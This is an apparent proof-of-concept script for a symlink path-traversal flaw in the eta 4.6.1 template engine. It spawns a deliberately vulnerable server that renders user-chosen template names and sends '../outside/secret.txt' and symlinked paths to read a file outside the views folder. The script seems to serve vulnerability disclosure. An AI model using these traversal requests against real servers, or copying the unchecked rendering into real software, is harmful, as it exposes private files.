import { spawn } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { request } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.ETA_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "eta/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set ETA_NODE_MODULES to a node_modules containing eta@4.6.1");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "4.6.1") {
  console.error(`Expected eta@4.6.1, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.ETA_PORT ?? 33231);
const base = `http://${hostAddress}:${port}`;
const lab = mkdtempSync(join(tmpdir(), "eta-symlink-repro-"));
const marker = "ETA_SYMLINK_SECRET_INDEPENDENT_9b71";
mkdirSync(join(lab, "views"));
mkdirSync(join(lab, "outside"));
writeFileSync(join(lab, "views/inside.eta"), "SAFE_INSIDE_TEMPLATE");
writeFileSync(join(lab, "outside/secret.txt"), marker);
symlinkSync(resolve(lab, "outside"), join(lab, "views/shared"), "dir");
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import http from "node:http";
import { Eta } from "eta";

const eta = new Eta({ views: new URL("./views", import.meta.url).pathname });
const server = http.createServer((req, res) => {
  const url = new URL(req.url, "http://localhost");
  try {
    const output = eta.render(String(url.searchParams.get("template") ?? ""), {});
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end(String(output));
  } catch (error) {
    res.writeHead(500, { "Content-Type": "text/plain" });
    res.end(String(error.message));
  }
});
server.listen(Number(process.env.PORT), process.env.BIND_HOST, () => {
  console.log("READY " + process.env.PUBLIC_BASE);
});
`,
);

const child = spawn(process.execPath, [join(lab, "server.mjs")], {
  cwd: lab,
  env: {
    ...process.env,
    NODE_ENV: "production",
    PORT: String(port),
    BIND_HOST: hostAddress,
    PUBLIC_BASE: base,
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const get = (path) =>
  new Promise((resolveRequest, rejectRequest) => {
    const req = request({ host: hostAddress, port, path, method: "GET" }, (response) => {
      let body = "";
      response.on("data", (chunk) => {
        body += chunk;
      });
      response.on("end", () => {
        resolveRequest({ status: response.statusCode, body });
      });
    });
    req.on("error", rejectRequest);
    req.end();
  });

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline && !serverOutput.includes("READY ")) {
    if (child.exitCode !== null) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  if (!serverOutput.includes("READY ")) throw new Error(`Server did not start: ${serverOutput}`);
  console.log(`eta=${installedVersion} listening=${base}`);
  console.log("symlink=views/shared -> ../outside (outside/secret.txt outside the views root)");

  for (const template of ["inside.eta", "../outside/secret.txt", "shared/secret.txt"]) {
    const path = `/render?template=${encodeURIComponent(template)}`;
    const response = await get(path);
    console.log(`request=GET ${path}`);
    console.log(`status=${response.status}`);
    console.log(`body=${JSON.stringify(response.body)}`);
  }
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
